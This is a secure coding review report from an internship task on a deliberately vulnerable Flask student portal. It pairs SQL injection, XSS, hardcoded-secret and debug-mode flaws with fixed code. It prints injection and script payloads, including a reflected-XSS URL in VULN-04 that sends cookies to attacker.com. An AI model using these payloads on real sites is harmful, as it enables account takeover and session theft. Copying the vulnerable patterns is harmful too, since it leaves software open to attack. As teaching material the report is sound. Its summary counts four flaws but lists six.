# 🔐 Secure Coding Review — Findings Report

**Project:** Student Portal Web Application  
**Language:** Python (Flask Framework)  
**Reviewed By:** Arunika S  
**Date:** June 2026  
**Internship:** CodeAlpha Cybersecurity Internship — Task 3  

---

## 1. Executive Summary

A security code review was performed on a Python Flask-based Student Portal web application. The review identified **4 critical/high security vulnerabilities** across authentication, database interaction, and output rendering layers. Each vulnerability has been documented with a description, risk level, proof-of-concept exploit, and remediation with corrected code.

---

## 2. Vulnerabilities Found

---

### 🔴 VULN-01: SQL Injection in Login (CRITICAL)

**File:** `vulnerable_app.py` — `/login` route  
**Risk Level:** 🔴 Critical  
**CWE Reference:** CWE-89 — Improper Neutralization of Special Elements in SQL Commands  

**Description:**  
User-supplied `username` and `password` fields are directly concatenated into an SQL query string without sanitization. An attacker can manipulate the query logic to bypass authentication entirely.

**Vulnerable Code:**
```python
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
c.execute(query)
```

**Exploit (Proof of Concept):**  
Enter the following in the username field:
```
' OR '1'='1
```
This transforms the query into:
```sql
SELECT * FROM users WHERE username='' OR '1'='1' AND password='anything'
```
Since `'1'='1'` is always true, the attacker gains access without a valid password.

**Remediation — Fixed Code:**
```python
# Use parameterized queries — input is treated as data, never as SQL
query = "SELECT * FROM users WHERE username=? AND password=?"
c.execute(query, (username, password))
```

**Why It Works:**  
Parameterized queries send the SQL structure and user data separately to the database engine. The engine never interprets the input as SQL — it's always treated as a literal value.

---

### 🔴 VULN-02: SQL Injection in Course Search (HIGH)

**File:** `vulnerable_app.py` — `/courses` route  
**Risk Level:** 🔴 High  
**CWE Reference:** CWE-89  

**Description:**  
The course search feature embeds user input directly into a `LIKE` SQL query, enabling data extraction or manipulation.

**Vulnerable Code:**
```python
query = f"SELECT * FROM courses WHERE name LIKE '%{search}%'"
c.execute(query)
```

**Exploit:**  
Enter in the search box:
```
' OR '1'='1
```
This dumps all records from the courses table regardless of the search term.

**Remediation — Fixed Code:**
```python
c.execute("SELECT * FROM courses WHERE name LIKE ?", (f"%{search}%",))
```

---

### 🟠 VULN-03: Stored XSS in Course Reviews (HIGH)

**File:** `vulnerable_app.py` — `/course/<id>` route  
**Risk Level:** 🟠 High  
**CWE Reference:** CWE-79 — Improper Neutralization of Input During Web Page Generation  

**Description:**  
User-submitted reviews are stored in the database and then rendered as raw HTML using `| safe` in the Jinja2 template. Any HTML or JavaScript submitted in a review will execute in every visitor's browser.

**Vulnerable Code:**
```python
# Reviews rendered without escaping:
reviews_html = "".join(f"<li><b>{r[2]}</b>: {r[3]}</li>" for r in reviews)
# In template:
{{ reviews_html | safe }}
```

**Exploit:**  
Submit the following as a review:
```html
<script>alert('Your session has been stolen! Cookie: ' + document.cookie)</script>
```
This script executes in the browser of every user who views that course page, enabling **cookie theft**, **session hijacking**, or **phishing redirects**.

**Remediation — Fixed Code:**
```python
import markupsafe

# Escape all user content before rendering
reviews_html = "".join(
    f"<li><b>{markupsafe.escape(r[2])}</b>: {markupsafe.escape(r[3])}</li>"
    for r in reviews
)
```
`markupsafe.escape()` converts `<script>` → `&lt;script&gt;`, rendering it as visible text instead of executable code.

---

### 🟠 VULN-04: Reflected XSS in Search Results (HIGH)

**File:** `vulnerable_app.py` — `/search` route  
**Risk Level:** 🟠 High  
**CWE Reference:** CWE-79  

**Description:**  
The search query parameter `q` is reflected directly into the HTML response via string concatenation, without escaping. An attacker can craft a malicious URL and trick a victim into clicking it.

**Vulnerable Code:**
```python
return render_template_string(
    "<h2>Search Results for: " + query + "</h2>"
)
```

**Exploit:**  
Share this crafted URL with a victim:
```
http://localhost:5000/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
```
When the victim clicks the link, their session cookie is sent to the attacker's server.

**Remediation — Fixed Code:**
```python
# Use Jinja2 template variable — auto-escaped by default
return render_template_string("""
    <h2>Search Results for: {{ query }}</h2>
""", query=query)
```
Jinja2 auto-escapes `{{ }}` variables, so `<script>` becomes `&lt;script&gt;` safely.

---

### 🟡 VULN-05: Hardcoded Weak Secret Key (MEDIUM)

**File:** `vulnerable_app.py` — Line 13  
**Risk Level:** 🟡 Medium  
**CWE Reference:** CWE-798 — Use of Hard-coded Credentials  

**Description:**  
Flask uses the `secret_key` to sign session cookies. A weak or hardcoded key can be brute-forced, allowing attackers to forge session cookies and impersonate any user.

**Vulnerable Code:**
```python
app.secret_key = "secret123"
```

**Remediation — Fixed Code:**
```python
import secrets
app.secret_key = secrets.token_hex(32)  # Generates a strong 64-character random key
```

---

### 🟡 VULN-06: Debug Mode Enabled in Production (MEDIUM)

**File:** `vulnerable_app.py` — Last line  
**Risk Level:** 🟡 Medium  
**CWE Reference:** CWE-94  

**Description:**  
Running Flask with `debug=True` exposes full stack traces and an interactive debugger in the browser when errors occur. Attackers can use this to read source code, environment variables, and execute arbitrary code.

**Vulnerable Code:**
```python
app.run(debug=True)
```

**Remediation:**
```python
app.run(debug=False)
```

---

## 3. Vulnerability Summary Table

| ID | Vulnerability | Location | Severity | Status |
|---|---|---|---|---|
| VULN-01 | SQL Injection — Login | `/login` | 🔴 Critical | ✅ Fixed |
| VULN-02 | SQL Injection — Search | `/courses` | 🔴 High | ✅ Fixed |
| VULN-03 | Stored XSS — Reviews | `/course/<id>` | 🟠 High | ✅ Fixed |
| VULN-04 | Reflected XSS — Search | `/search` | 🟠 High | ✅ Fixed |
| VULN-05 | Hardcoded Secret Key | `app.py` | 🟡 Medium | ✅ Fixed |
| VULN-06 | Debug Mode in Production | `app.py` | 🟡 Medium | ✅ Fixed |

---

## 4. Secure Coding Best Practices

Based on the findings, the following practices should always be followed:

1. **Never concatenate user input into SQL queries** — always use parameterized queries or ORM libraries like SQLAlchemy.
2. **Always escape output** — use `markupsafe.escape()` or Jinja2 template variables (`{{ }}`) instead of `| safe`.
3. **Validate and sanitize all inputs** — check type, length, and format before processing.
4. **Never hardcode secrets** — use environment variables or a secrets manager.
5. **Disable debug mode** in any production or public-facing environment.
6. **Hash passwords** — use `werkzeug.security.generate_password_hash()` instead of plain text storage.
7. **Apply the principle of least privilege** — database users should only have the permissions they need.

---

## 5. Tools Used

| Tool | Purpose |
|---|---|
| Manual Code Review | Identifying logic flaws and insecure patterns |
| Python / Flask | Application language and framework |
| SQLite | Database for demonstration |
| Markupsafe | Output escaping library |
| OWASP Top 10 | Reference standard for web vulnerabilities |

---

## 6. References

- OWASP Top 10: https://owasp.org/www-project-top-ten/
- CWE-89 (SQL Injection): https://cwe.mitre.org/data/definitions/89.html
- CWE-79 (XSS): https://cwe.mitre.org/data/definitions/79.html
- Flask Security Guide: https://flask.palletsprojects.com/en/stable/security/
- Python Markupsafe Docs: https://markupsafe.palletsprojects.com/

---

*Report prepared as part of CodeAlpha Cybersecurity Internship — Task 3: Secure Coding Review*
